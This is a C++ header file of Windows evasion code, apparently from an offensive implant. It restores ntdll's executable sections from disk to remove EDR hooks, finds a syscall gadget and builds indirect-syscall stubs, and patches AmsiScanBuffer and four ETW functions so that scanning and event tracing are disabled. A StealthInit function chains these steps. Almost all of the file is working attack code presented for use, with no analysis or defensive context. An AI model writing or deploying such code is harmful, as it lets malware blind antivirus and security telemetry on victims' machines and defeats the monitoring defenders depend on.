#pragma once
// L1/L2/L4: ntdll .text restore, indirect-syscall stubs, AMSI/ETW suppression.
// Called once, first thing after Resolve().
#include <windows.h>
#include <winternl.h>
#include <wchar.h>
#include <vector>
#include <string>
#include <cstring>

static PVOID g_sys_gadget = nullptr;

static bool RestoreNtdll() {
    wchar_t p[MAX_PATH];
    if (!GetSystemDirectoryW(p, MAX_PATH)) return false;
    wcscat_s(p, MAX_PATH, L"\\ntdll.dll");
    HANDLE f = CreateFileW(p, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return false;
    DWORD sz = GetFileSize(f, nullptr);
    if (!sz || sz > 0x4000000) { CloseHandle(f); return false; }
    std::vector<BYTE> raw(sz);
    DWORD rd = 0;
    BOOL ok = ReadFile(f, raw.data(), sz, &rd, nullptr);
    CloseHandle(f);
    if (!ok || rd != sz) return false;

    auto* dos = (PIMAGE_DOS_HEADER)raw.data();
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto* nt = (PIMAGE_NT_HEADERS)(raw.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;

    HMODULE cur = GetModuleHandleW(L"ntdll.dll");
    if (!cur) return false;
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (!(sec->Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        DWORD len = sec->SizeOfRawData < sec->Misc.VirtualSize
                  ? sec->SizeOfRawData : sec->Misc.VirtualSize;
        if (!len || !sec->PointerToRawData) continue;
        if ((size_t)sec->PointerToRawData + len > raw.size()) continue;
        BYTE* dst = (BYTE*)cur + sec->VirtualAddress;
        DWORD old = 0;
        if (!VirtualProtect(dst, len, PAGE_EXECUTE_READWRITE, &old)) continue;
        memcpy(dst, raw.data() + sec->PointerToRawData, len);
        VirtualProtect(dst, len, old, &old);
    }
    return true;
}

static bool InitGadget() {
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (!n) return false;
    auto* dos = (PIMAGE_DOS_HEADER)n;
    auto* nt = (PIMAGE_NT_HEADERS)((PBYTE)n + dos->e_lfanew);
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (!(sec->Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        BYTE* s = (BYTE*)n + sec->VirtualAddress;
        for (DWORD j = 0; j + 2 < sec->Misc.VirtualSize; j++)
            if (s[j] == 0x0F && s[j + 1] == 0x05 && s[j + 2] == 0xC3) {
                g_sys_gadget = s + j;
                return true;
            }
    }
    return false;
}

static DWORD Ssn(const char* name) {
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (!n) return 0;
    BYTE* p = (BYTE*)GetProcAddress(n, name);
    if (!p) return 0;
    if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8)
        return *(DWORD*)(p + 4);
    for (int i = 0; i < 24; i++)
        if (p[i] == 0xB8 && p[i + 5] == 0x00 && p[i + 6] == 0x00)
            return *(DWORD*)(p + i + 1);
    return 0;
}

static void* SysStub(const char* name) {
    if (!g_sys_gadget) return nullptr;
    DWORD s = Ssn(name);
    if (!s) return nullptr;
    BYTE* m = (BYTE*)VirtualAlloc(nullptr, 32, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!m) return nullptr;
    const BYTE code[] = { 0x4C,0x8B,0xD1, 0xB8,0,0,0,0, 0xFF,0x25,0,0,0,0,0, 0,0,0,0,0,0,0,0 };
    memcpy(m, code, sizeof(code));
    *(DWORD*)(m + 4) = s;
    *(ULONGLONG*)(m + 14) = (ULONGLONG)g_sys_gadget;
    return m;
}

// S_OK + AMSI_RESULT_CLEAN, and leave the caller's result pointer zeroed.
static bool PatchAmsi() {
    HMODULE a = GetModuleHandleW(L"amsi.dll");
    if (!a) a = LoadLibraryW(L"amsi.dll");
    if (!a) return false;
    BYTE* f = (BYTE*)GetProcAddress(a, "AmsiScanBuffer");
    if (!f) return false;
    DWORD old = 0;
    if (!VirtualProtect(f, 16, PAGE_EXECUTE_READWRITE, &old)) return false;
    const BYTE c[] = { 0x48,0x8B,0x44,0x24,0x30, 0xC7,0x00,0,0,0,0, 0x33,0xC0, 0xC3 };
    memcpy(f, c, sizeof(c));
    VirtualProtect(f, 16, old, &old);
    return true;
}

// x64: caller cleans the stack, so plain ret. All four providers.
static bool PatchEtw() {
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (!n) return false;
    static const char* k[] = { "EtwEventWrite", "EtwEventWriteFull",
                               "EtwEventWriteEx", "NtTraceEvent" };
    bool any = false;
    for (auto* nm : k) {
        BYTE* f = (BYTE*)GetProcAddress(n, nm);
        if (!f) continue;
        DWORD old = 0;
        if (!VirtualProtect(f, 8, PAGE_EXECUTE_READWRITE, &old)) continue;
        const BYTE c[] = { 0x33,0xC0, 0xC3 };
        memcpy(f, c, sizeof(c));
        VirtualProtect(f, 8, old, &old);
        any = true;
    }
    return any;
}

static void StealthInit() { RestoreNtdll(); InitGadget(); PatchEtw(); PatchAmsi(); }